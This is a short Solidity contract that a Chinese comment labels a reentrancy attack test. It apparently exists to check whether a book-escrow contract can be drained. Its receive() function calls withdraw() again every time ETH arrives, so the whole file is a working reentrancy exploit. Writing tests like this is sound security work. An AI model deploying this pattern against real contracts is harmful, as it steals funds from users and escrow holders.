// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface IBookEscrow {
    function listBook(bytes32, string calldata, uint256) external payable returns (uint256);
    function cancelListing(uint256) external;
    function withdraw() external;
}
// 重入攻擊測試：收到 ETH 時再呼叫一次 withdraw()
contract Attacker {
    IBookEscrow public target;
    constructor(address t) { target = IBookEscrow(t); }
    function setup() external payable {
        uint256 id = target.listBook{value: msg.value}(bytes32(0), "ipfs://x", 1 ether);
        target.cancelListing(id);
    }
    function attack() external { target.withdraw(); }
    receive() external payable { target.withdraw(); }
}
